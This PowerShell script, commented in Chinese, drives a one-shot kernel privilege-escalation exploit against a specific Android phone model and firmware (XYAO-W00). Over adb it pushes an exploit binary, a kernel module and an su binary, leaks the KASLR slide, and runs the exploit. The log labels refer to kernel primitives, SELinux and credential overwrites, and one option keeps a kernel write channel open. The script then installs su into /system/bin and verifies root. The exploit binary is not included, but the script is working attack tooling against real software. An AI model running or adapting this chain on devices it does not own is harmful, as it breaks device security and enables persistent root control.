#!/usr/bin/env pwsh
# XYAO-W00 root 权限管理器（BakaSU late-load）一次性运行脚本
# 用法: pwsh -File .\scripts\root-mgr.ps1 [-Serial 序列号] [-KeepLeak] [-SkipSoftReboot] [-NoSuOverlay]
# 同 boot 只允许触发一次 exploit；失败/成功后都不要在同一 boot 重试。
param([string]$Serial = '', [switch]$KeepLeak, [switch]$SkipSoftReboot, [switch]$NoSuOverlay, [string]$ExtraEnv = '', [string]$BinPath = '')
chcp 65001 | Out-Null
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
$OutputEncoding = [System.Text.Encoding]::UTF8
$script:stageWatch = [System.Diagnostics.Stopwatch]::StartNew()
$script:stageLast = 0.0
function Start-Phase([int]$Step, [int]$Total, [string]$Title) {
    Write-Host ''
    Write-Host ("=== [阶段 {0}/{1}] {2} ===" -f $Step, $Total, $Title)
}
function Complete-Phase([string]$Title) {
    $elapsed = $script:stageWatch.Elapsed.TotalSeconds
    Write-Host ('[耗时] {0} 完成 (+{1:F2}s | 累计 {2:F2}s)' -f $Title, ($elapsed - $script:stageLast), $elapsed)
    $script:stageLast = $elapsed
}
$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent $PSScriptRoot
if ($BinPath) {
    $bin = (Resolve-Path -LiteralPath $BinPath -ErrorAction Stop).Path
} else {
    $bin = Join-Path $root 'bin\xyao-root-mgr'
}
$assetDir = Join-Path $root 'assets\bakasu'
$logdir = Join-Path $root 'logs'
New-Item -ItemType Directory -Force -Path $logdir | Out-Null

if (-not $Serial) { $Serial = $env:ANDROID_SERIAL }
$adbArgs = @(); if ($Serial) { $adbArgs = @('-s', $Serial) }

function Fail([string]$msg, [int]$code = 1) { Write-Host "[-] 失败: $msg"; exit $code }

# 模式类开关由脚本参数统一控制，禁止经 -ExtraEnv 注入 XYAO_NO_SU_OVERLAY 造成宿主机与设备端模式不一致。
if ($ExtraEnv -match '(^|\s)XYAO_NO_SU_OVERLAY=') {
    Fail '请使用 -NoSuOverlay 开关，不要在 -ExtraEnv 中传入 XYAO_NO_SU_OVERLAY（避免宿主机与设备端模式不一致）'
}

Start-Phase 1 5 '本地资产校验与设备环境检查'
# 本地 BakaSU 资产校验统一走 verify_assets.py；哈希唯一来源是 assets/bakasu/manifest.json。
$verifyAssets = Join-Path $PSScriptRoot 'verify_assets.py'
$py = Get-Command python -ErrorAction SilentlyContinue
if (-not $py) { Fail '未找到 python，无法校验 assets/bakasu 资产（需要 Python 3）' }
$assetCheck = (& $py.Source $verifyAssets --assets-only --fetch 2>&1 | Out-String)
if ($LASTEXITCODE -ne 0) {
    Write-Host $assetCheck.TrimEnd()
    Fail '本地 BakaSU 资产完整性校验失败（详情见上）'
}
if (-not (Test-Path -LiteralPath $bin)) { Fail "缺少可执行文件 $bin（请先运行 build.ps1 -OutName xyao-root-mgr）" }
Write-Host '[+] 本地 BakaSU 资产与二进制文件校验通过'

$st = (& adb devices | Out-String)
if ($Serial) { $online = $st -match ([regex]::Escape($Serial) + '\s+device') }
else { $online = $st -match '\sdevice\s' }
if (-not $online) { Fail '设备不在线，请检查 USB 连接与 adb devices' }

$model = (& adb @adbArgs shell 'getprop ro.product.model' | Out-String).Trim()
$inc = (& adb @adbArgs shell 'getprop ro.build.version.incremental' | Out-String).Trim()
if ($model -ne 'XYAO-W00' -or $inc -notmatch '^104\.2\.0\.251') {
    Fail "当前脚本仅支持 XYAO-W00 / 104.2.0.251，检测到设备为: $model / $inc"
}

# 刚开机时 adbd 可能早于 PackageManager 可用；先等系统 boot_completed。
$bootDeadline = (Get-Date).AddSeconds(120)
$waitBootPrinted = $false
while ((& adb @adbArgs shell 'getprop sys.boot_completed' | Out-String).Trim() -ne '1') {
    if (-not $waitBootPrinted) {
        Write-Host '[*] 设备正在开机，等待系统启动完成 (sys.boot_completed=1)...'
        $waitBootPrinted = $true
    }
    if ((Get-Date) -gt $bootDeadline) { Fail '等待 sys.boot_completed=1 超时（120 秒）' }
    Start-Sleep -Seconds 2
}

$bootId = (& adb @adbArgs shell 'cat /proc/sys/kernel/random/boot_id' | Out-String).Trim()
if ($bootId -notmatch '^[0-9a-fA-F-]{36}$') { Fail "无法读取有效的 boot_id: $bootId" }
$binSha = (Get-FileHash -LiteralPath $bin -Algorithm SHA256).Hash.ToLower()
# 这些字段不在设备侧临界窗口内采集，用来区分开机时长、负载和可用 CPU 的混杂。
$metaOut = (& adb @adbArgs shell 'cat /proc/uptime; cat /proc/loadavg; grep "^Cpus_allowed_list:" /proc/self/status; grep "^Cpus_allowed:" /proc/self/status' 2>&1 | Out-String).Trim()
$metaLines = @($metaOut -split '\r?\n' | ForEach-Object { $_.Trim() } | Where-Object { $_ -ne '' })
$uptimeSec = if ($metaLines.Count -ge 1 -and ($metaLines[0] -match '^([0-9.]+)')) { ('{0:F1}s' -f [double]$Matches[1]) } else { '?' }
$loadStr = if ($metaLines.Count -ge 2) { (($metaLines[1] -split '\s+')[0..2] -join ' ') } else { '?' }
# 分核已写死为 consumer CPU 4 / waiter CPU 8（src/prim/prim.cpp）；不允许的 CPU 会导致 sched_setaffinity 失败。
$cpuLine = ($metaLines | Where-Object { $_ -match '^Cpus_allowed_list:' } | Select-Object -First 1)
if (-not $cpuLine) { Fail '读不到 Cpus_allowed_list，无法确认分核所需的 CPU 4/8' }
$cpuSpec = ($cpuLine -replace '^Cpus_allowed_list:\s*', '').Trim()
$cpuMaskLine = ($metaLines | Where-Object { $_ -match '^Cpus_allowed:' } | Select-Object -First 1)
$cpuMask = if ($cpuMaskLine) { ($cpuMaskLine -replace '^Cpus_allowed:\s*', '').Trim() } else { '?' }
Write-Host "[环境] 设备=$model ($inc) | 开机时长=$uptimeSec | 负载=$loadStr | 可用CPU=$cpuSpec (掩码 $cpuMask)"
Write-Host "[环境] boot_id=$bootId | 二进制=$(Split-Path -Leaf $bin) (SHA256: $binSha)"
$allowedCpus = @()
foreach ($part in ($cpuSpec -split ',')) {
    if ($part -match '^(\d+)-(\d+)$') { $allowedCpus += [int]$Matches[1]..[int]$Matches[2] }
    elseif ($part -match '^\d+$') { $allowedCpus += [int]$part }
}
if (($allowedCpus -notcontains 4) -or ($allowedCpus -notcontains 8)) { Fail "当前允许的 CPU 核心不包含分核所需的 CPU 4/8: $cpuSpec" }
$stateFile = Join-Path $logdir 'root-mgr-last-boot.txt'
if (Test-Path -LiteralPath $stateFile) {
    $lastBoot = (Get-Content -LiteralPath $stateFile -TotalCount 1).Trim()
    if ($lastBoot -eq $bootId) {
        Fail "本次开机已执行过提权（boot_id=$bootId）；为避免内核异常，请手动重启设备后再试" 3
    }
}

# 同 boot 的模块/overlay 只应存在一次；存在就 fail-closed。
$modLine = (& adb @adbArgs shell 'grep "^kernelsu " /proc/modules' 2>&1 | Out-String).Trim()
if ($modLine -match '^kernelsu ') { Fail 'kernelsu 模块已加载（本次开机已激活过），请手动重启后再试' }
& adb @adbArgs shell 'test -e /system/bin/su' | Out-Null
if ($LASTEXITCODE -eq 0) { Fail '检测到 /system/bin/su 已存在，本次开机不重复挂载' }
& adb @adbArgs shell 'test -e /mnt/xyao-su-overlay' | Out-Null
if ($LASTEXITCODE -eq 0) { Fail '检测到 /mnt/xyao-su-overlay 已存在，本次开机不重复挂载' }
Write-Host '[+] 设备状态干净，满足本次开机运行条件'
Complete-Phase '环境与安全预检'

Start-Phase 2 5 '推送资产、校验管理器并探测 KASLR 偏移'
# /data/local/tmp 跨重启保留；用 boot_id 前缀避免上轮 root 0700 目录挡住本轮 shell push。
$mgrDir = "/data/local/tmp/xyao-mgr-$($bootId.Substring(0,8))"
& adb @adbArgs shell "rm -rf $mgrDir; mkdir -p $mgrDir; chmod 700 $mgrDir" | Out-Null
if ($LASTEXITCODE -ne 0) { Fail "无法创建设备端工作目录 $mgrDir" }
# 上一 boot 的 mgrDir 会被 rootmgr 收紧为 0700/root，不能复用；另设 shell 持有的跨 boot 缓存。
$assetCache = '/data/local/tmp/xyao-asset-cache'
& adb @adbArgs shell "mkdir -p $assetCache; chmod 700 $assetCache" | Out-Null
if ($LASTEXITCODE -ne 0) { Fail "无法创建设备端缓存目录 $assetCache" }

function Push-Md5([string]$local, [string]$remote) {
    $md5 = (Get-FileHash -LiteralPath $local -Algorithm MD5).Hash.ToLower()
    $remoteMd5 = (& adb @adbArgs shell "md5sum $remote" 2>$null | Out-String)
    # 目标路径跨 boot 保留且内容未变时，上传/md5 校验都是纯开销；只有远端哈希不一致才推送。
    if ($LASTEXITCODE -eq 0 -and $remoteMd5 -match $md5) { return $false }
    & adb @adbArgs push $local $remote | Out-Null
    if ($LASTEXITCODE -ne 0) { throw "adb push 失败: $remote" }
    $o = (& adb @adbArgs shell "md5sum $remote" | Out-String)
    if ($o -notmatch $md5) { throw "md5 不一致: $remote -> $($o.Trim())" }
    return $true
}

$uploaded = 0
if (Push-Md5 $bin '/data/local/tmp/xyao-root-mgr') { $uploaded++ }
& adb @adbArgs shell 'chmod 755 /data/local/tmp/xyao-root-mgr' | Out-Null
foreach ($asset in 'libksud.so','bakasu-custom.ko','su','BakaSU.apk') {
    if (Push-Md5 (Join-Path $assetDir $asset) "$assetCache/$asset") { $uploaded++ }
}
# 缓存不被 rootmgr.cpp 的 chown 影响；每 boot 只在本机复制到该 boot 的 mgrDir。
& adb @adbArgs shell "cp $assetCache/libksud.so $mgrDir/libksud.so && cp $assetCache/bakasu-custom.ko $mgrDir/bakasu-custom.ko && cp $assetCache/su $mgrDir/su && cp $assetCache/BakaSU.apk $mgrDir/BakaSU.apk" | Out-Null
if ($LASTEXITCODE -ne 0) { throw '复制设备端资产缓存失败' }
Write-Host "[+] 设备端文件就绪 -> $mgrDir (新上传 $uploaded 项，复用缓存 $(5-$uploaded) 项，MD5 校验通过)"

# Manager 必须在 exploit 之前装好；此时仍是普通 shell 权限。
$pkg = 'com.resukisu.resukisu'
$apkSha = (Get-Content -LiteralPath (Join-Path $assetDir 'manifest.json') -Raw | ConvertFrom-Json).files.'BakaSU.apk'
$needInstall = $true
$pmPath = (& adb @adbArgs shell "pm path $pkg" 2>$null | Out-String).Trim()
$installedApk = ''
$dump = ''
$ih = ''
if ($pmPath -match 'package:(\S+base\.apk)') {
    $installedApk = $Matches[1]
    $dump = (& adb @adbArgs shell "dumpsys package $pkg" | Out-String)
    $ih = (& adb @adbArgs shell "sha256sum $installedApk" 2>$null | Out-String)
    if (($dump -match 'versionCode=35341') -and ($ih -match $apkSha)) { $needInstall = $false }
}
if ($needInstall) {
    Write-Host '[*] 正在预安装 BakaSU 管理器 (adb install -r)...'
    # 设备端 pm install 曾留下过“PM 记录在、但 /data/app 目录消失”的失效安装；
    # host 端 adb install 先 stream 到系统再落盘，安装后必须校验路径/哈希/入口。
    $inst = (& adb @adbArgs install -r (Join-Path $assetDir 'BakaSU.apk') 2>&1 | Out-String)
    if ($inst -notmatch 'Success') { Fail "BakaSU 管理器安装失败: $inst" }
    $pmPath = (& adb @adbArgs shell "pm path $pkg" 2>$null | Out-String).Trim()
    if ($pmPath -notmatch 'package:(\S+base\.apk)') { Fail "pm path 未返回有效的 base.apk 路径: $pmPath" }
    $installedApk = $Matches[1]
    $dump = (& adb @adbArgs shell "dumpsys package $pkg" | Out-String)
    $ih = (& adb @adbArgs shell "sha256sum $installedApk" 2>$null | Out-String)
}
if ($dump -notmatch 'versionCode=35341') { Fail '已安装 BakaSU 管理器版本异常（期望 versionCode=35341）' }
if ($ih -notmatch $apkSha) { Fail "已安装 BakaSU 管理器的 APK SHA256 校验不符: $ih" }
# Activity 解析不是 exploit 的前置条件；锁屏时不再等 20 秒，只查一次就继续。
$actOut = (& adb @adbArgs shell "cmd package resolve-activity --brief --user 0 -a android.intent.action.MAIN -c android.intent.category.LAUNCHER $pkg" 2>&1 | Out-String).Trim()
$actResolved = $actOut -match 'com\.resukisu\.resukisu/org\.bakasu\.bakasu\.ui\.MainActivity'
if (-not $actResolved) {
    Write-Host '[!] 提示: 管理器主界面暂不可解析（可能设备尚未解锁）；已确认 APK 安装有效，将继续执行提权'
}
Write-Host "[+] BakaSU 管理器校验通过: $pkg (versionCode=35341)"
# 触发 exploit 前停掉可能随系统启动的 Manager，减少无关后台活动。
& adb @adbArgs shell "am force-stop $pkg" | Out-Null

$o = (& adb @adbArgs shell 'LEAK_ONLY=1 /data/local/tmp/xyao-root-mgr' 2>&1 | Out-String)
if ($o -notmatch '\(0x([0-9a-fA-F]+) B\)') { Fail "KASLR 偏移探测失败: $o" }
$slide = $Matches[1]
Write-Host "[+] 已获取内核随机化偏移: slide=0x$slide"
Complete-Phase '资产推送与 KASLR 探测'
$prepSecs = $script:stageWatch.Elapsed.TotalSeconds

Start-Phase 3 5 '执行一次性提权与 BakaSU late-load'
# 从这一刻起本 boot 已消费 exploit 机会；先落盘标记，避免意外重试。
Set-Content -LiteralPath $stateFile -Value $bootId -Encoding ascii
$ts = Get-Date -Format 'yyyyMMdd-HHmmss'
$log = Join-Path $logdir "root-mgr-$ts.log"
$kl = if ($KeepLeak) { 'XYAO_KEEP_LEAK=1 ' } else { '' }
$noOv = if ($NoSuOverlay) { 'XYAO_NO_SU_OVERLAY=1 ' } else { '' }
$extra = if ($ExtraEnv) { $ExtraEnv.Trim() + ' ' } else { '' }
if ($extra) { Write-Host "[*] 附加设备环境变量: $($ExtraEnv.Trim())" }
if ($NoSuOverlay) { Write-Host '[*] 模式说明: 已启用 -NoSuOverlay，跳过 /system/bin 挂载，仅部署受控路径 /data/local/tmp/xyao-su' }
if ($KeepLeak) { Write-Host '[!] 风险提示: 已启用 -KeepLeak，将保留内核写通道到下次重启' }
$extraXyaoVerbose = $null
$extraVerbose = $null
foreach ($m in [regex]::Matches($extra, '(?:^|\s)(XYAO_VERBOSE|VERBOSE)=([^\s]*)')) {
    if ($m.Groups[1].Value -eq 'XYAO_VERBOSE') { $extraXyaoVerbose = $m.Groups[2].Value }
    else { $extraVerbose = $m.Groups[2].Value }
}
# 与设备端 src/tools.cpp:poc_verbose() 保持一致：优先 XYAO_VERBOSE，空/未设时回退 VERBOSE，非空且非 "0" 即开启。
$effectiveVerbose = if ($extraXyaoVerbose) { $extraXyaoVerbose } else { $extraVerbose }
$verbose = [bool]($effectiveVerbose -and $effectiveVerbose -ne '0')
$cmd = $kl + $extra + $noOv + "XYAO_ROOT_MGR=1 XYAO_MGR_DIR=$mgrDir SLIDE=0x$slide /data/local/tmp/xyao-root-mgr"
Write-Host "[*] 正在设备端运行提权与 BakaSU 加载（日志将实时保存至 $log）..."
$displayPattern = 'XYAO-PROGRESS|XYAO_ROOT_MGR|XYAO_POC_CHECK|XYAO-W00 root|XYAO PoC|\[(启动|环境|地址|KASLR|原语1|进程定位|原语2|SELinux|凭据|收尾|通道清理|mgr|check|persist|错误|警告)\]'
$lines = [System.Collections.Generic.List[string]]::new()
$sw = [System.IO.StreamWriter]::new($log, $false, [System.Text.UTF8Encoding]::new($false))
$sw.AutoFlush = $true
$prevEAP = $ErrorActionPreference
$ErrorActionPreference = 'Continue'
try {
    & adb @adbArgs shell $cmd 2>&1 | ForEach-Object {
        $line = "$_".TrimEnd()
        $sw.WriteLine($line)
        $lines.Add($line)
        if ($line.Trim() -ne '' -and ($verbose -or $line -notmatch '\[DBG\]') -and ($line -match $displayPattern)) {
            Write-Host $line
        }
    }
} finally {
    $ErrorActionPreference = $prevEAP
    $sw.Dispose()
}
$out = $lines -join "`n"
if ($out -notmatch 'XYAO_ROOT_MGR: READY') {
    Write-Host "[-] FAIL: 未检测到 XYAO_ROOT_MGR: READY（设备通常会自动重启，待上线后再试；若持续卡死请强行重启）-- 完整日志: $log"
    exit 2
}
Write-Host "[+] 核心提权与 BakaSU 加载就绪 -- 完整日志: $log"
Complete-Phase '提权与 BakaSU 加载'
$exploitSecs = $script:stageWatch.Elapsed.TotalSeconds - $prepSecs

Start-Phase 4 5 '软重启激活模块并拉起管理器'
# late-load 不会执行模块的 post-fs-data.sh 也不会重启 zygote，Zygisk Next / LSPosed 需经一次 soft-reboot 生效。
$softRebootSecs = 0.0
if ($SkipSoftReboot) {
    Write-Host '[*] 已指定 -SkipSoftReboot：跳过软重启（Zygisk Next / LSPosed 等模块需手动软重启后生效）'
} else {
    $srStartSecs = $script:stageWatch.Elapsed.TotalSeconds
    $oldZygoteRaw = (& adb @adbArgs shell 'pidof zygote64' 2>$null | Out-String).Trim()
    $oldZygote = (@($oldZygoteRaw -split '\s+' | Where-Object { $_ -match '^\d+$' }) | Select-Object -First 1)
    $suBin = if ($NoSuOverlay) { '/data/local/tmp/xyao-su' } else { '/system/bin/su' }
    Write-Host "[*] 正在执行软重启 (ksud soft-reboot) 以激活 Zygisk/模块（原 zygote64 PID=$oldZygote）..."
    $srOut = (& adb @adbArgs shell "$suBin -c '/data/adb/ksud soft-reboot'" 2>&1 | Out-String).Trim()
    if ($LASTEXITCODE -ne 0) { Fail "ksud soft-reboot 触发失败 (exit=$LASTEXITCODE): $srOut" }
    $srDeadline = (Get-Date).AddSeconds(120)
    $seenZero = $false
    $newZygote = ''
    $bc = ''
    while ($true) {
        $bc = (& adb @adbArgs shell 'getprop sys.boot_completed' 2>$null | Out-String).Trim()
        $zRaw = (& adb @adbArgs shell 'pidof zygote64' 2>$null | Out-String).Trim()
        $z = (@($zRaw -split '\s+' | Where-Object { $_ -match '^\d+$' }) | Select-Object -First 1)
        if ($bc -eq '0') { $seenZero = $true }
        # 以新 zygote64 PID 且 sys.boot_completed 回到 1 为准；若触发前未读到旧 PID，则要求先观察到 0 再回到 1。
        $zygoteChanged = if ($oldZygote) { $z -and ($z -ne $oldZygote) } else { $seenZero -and [bool]$z }
        if ($zygoteChanged -and ($bc -eq '1')) {
            $newZygote = $z
            break
        }
        if ((Get-Date) -gt $srDeadline) {
            Fail "软重启未在 120 秒内完成（oldZygote=$oldZygote, curZygote=$z, boot_completed=$bc, seenZero=$seenZero）"
        }
        Start-Sleep -Seconds 1
    }
    $softRebootSecs = $script:stageWatch.Elapsed.TotalSeconds - $srStartSecs
    Write-Host ("[+] 软重启完成: zygote64 PID {0} -> {1} (耗时 {2:F2}s)" -f $oldZygote, $newZygote, $softRebootSecs)
}

# overlay/soft-reboot 后重启 Manager，让它重新走 zygote 的 FD 注入路径。
& adb @adbArgs shell "am force-stop $pkg" | Out-Null
$startOut = (& adb @adbArgs shell ("am start -n " + $pkg + "/org.bakasu.bakasu.ui.MainActivity") 2>&1 | Out-String).Trim()
if ($startOut -notmatch 'Error') {
    Write-Host '[*] 已拉起 BakaSU 管理器，等待 [ksu_driver] 驱动句柄注入完成...'
}
# 固定等待既会拖慢已就绪的 Manager，也可能在启动较慢时提前误判。以 pid 和 ksu_driver FD 同时就绪为准，成功即继续。
$managerWait = [System.Diagnostics.Stopwatch]::StartNew()
$managerReady = $false
$mgrPidAfter = ''
while ($managerWait.Elapsed.TotalSeconds -lt 30) {
    if ($startOut -match 'Error') { break }
    $mgrPidAfter = (& adb @adbArgs shell "pidof $pkg" | Out-String).Trim()
    if ($mgrPidAfter -match '^\d+') {
        $mgrPidAfter = (@($mgrPidAfter -split '\s+' | Where-Object { $_ -match '^\d+$' }) | Select-Object -First 1)
        $fdCheck = (& adb @adbArgs shell "/data/local/tmp/xyao-root-mgr --client -c 'ls -l /proc/$mgrPidAfter/fd'" 2>&1 | Out-String)
        if ($fdCheck -match 'ksu_driver') { $managerReady = $true; break }
    }
    Start-Sleep -Milliseconds 200
}
if ($managerReady) {
    Write-Host "[+] BakaSU 管理器就绪: PID=$mgrPidAfter, 已持有 [ksu_driver] 驱动句柄 (等待 $([math]::Round($managerWait.Elapsed.TotalSeconds,2))s)"
}

$verifyArgs = @('-NoProfile', '-File', (Join-Path $PSScriptRoot 'verify-root-mgr.ps1'), '-Serial', $Serial, '-WaitSeconds', '0')
if ($KeepLeak) { $verifyArgs += '-KeepLeak' }
if ($NoSuOverlay) { $verifyArgs += '-NoSuOverlay' }
if (-not $managerReady -and ($startOut -match 'Error' -or $mgrPidAfter -notmatch '^\d+')) {
    # 锁屏时 Manager 的 Activity/zygote 进程可能还起不来；核心 /system/bin/su 不依赖 Manager 进程。
    Write-Host '[!] 管理器界面未能启动（通常因设备未解锁屏幕）；将跳过界面检查并先验收底层 root 链路，解锁后手动打开管理器或重新运行 verify-root-mgr.ps1 即可'
    $verifyArgs += '-SkipManagerCheck'
}
Complete-Phase '软重启与管理器拉起'

Start-Phase 5 5 '独立复核与收尾汇总'
$verifyStartSecs = $script:stageWatch.Elapsed.TotalSeconds
& pwsh @verifyArgs
$verifyCode = $LASTEXITCODE
Complete-Phase '独立验收'
$totalSecs = $script:stageWatch.Elapsed.TotalSeconds
Write-Host ('[耗时汇总] 准备 {0:F2}s | 提权与加载 {1:F2}s | 软重启 {2:F2}s | 独立验收 {3:F2}s | 总计 {4:F2}s' -f $prepSecs, $exploitSecs, $softRebootSecs, ($totalSecs - $verifyStartSecs), $totalSecs)
exit $verifyCode
